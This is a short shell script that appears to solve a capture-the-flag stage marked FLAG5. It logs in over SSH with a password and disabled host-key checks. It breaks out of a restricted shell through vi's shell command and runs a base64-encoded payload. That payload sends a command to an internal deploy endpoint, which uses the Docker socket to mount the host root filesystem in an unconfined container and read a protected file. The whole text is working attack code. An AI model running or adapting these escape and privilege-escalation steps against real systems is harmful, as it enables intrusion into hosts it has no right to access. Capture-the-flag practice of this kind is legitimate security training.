T=<TARGET_IP>; P="<DEPLOY_PASS>"
runb(){ B=$(printf '%s' "$1" | base64 -w0); sshpass -p "$P" ssh -tt -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -p 4117 relay@$T "vi -c \":set shell=/bin/sh\" -c \":!echo $B | /bin/base64 -d > /tmp/s.sh; /bin/bash /tmp/s.sh > /tmp/o 2>&1\" -c \":q!\"" >/dev/null 2>&1; sshpass -p "$P" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -p 4117 relay@$T "cat /tmp/o" 2>/dev/null; }
runb '
export PATH=/bin:/usr/bin:/sbin
CMD="chroot /host /usr/bin/docker -H unix:///run/docker.sock run --rm --security-opt apparmor=unconfined -v /:/rootfs alpine:3.20 cat /rootfs/opt/relay/vault/flag.txt 2>&1"
echo FLAG5:; curl -s -m60 http://172.20.0.2:8000/deploy --data-binary "$CMD"
'
